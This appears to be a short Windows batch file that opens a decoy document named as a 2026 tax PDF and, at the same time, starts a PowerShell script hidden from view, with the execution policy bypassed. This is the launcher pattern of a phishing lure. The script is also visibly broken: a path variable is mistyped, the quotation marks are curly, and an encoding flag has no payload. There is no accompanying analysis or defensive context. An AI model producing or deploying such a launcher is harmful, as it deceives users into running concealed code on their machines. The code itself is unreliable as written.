@echo off
start /b %~dp0Taxes2026.pdf
start /B powershell.exe -File “%dp0yogi.ps1” -nop -ep bypass -w 1 -enc
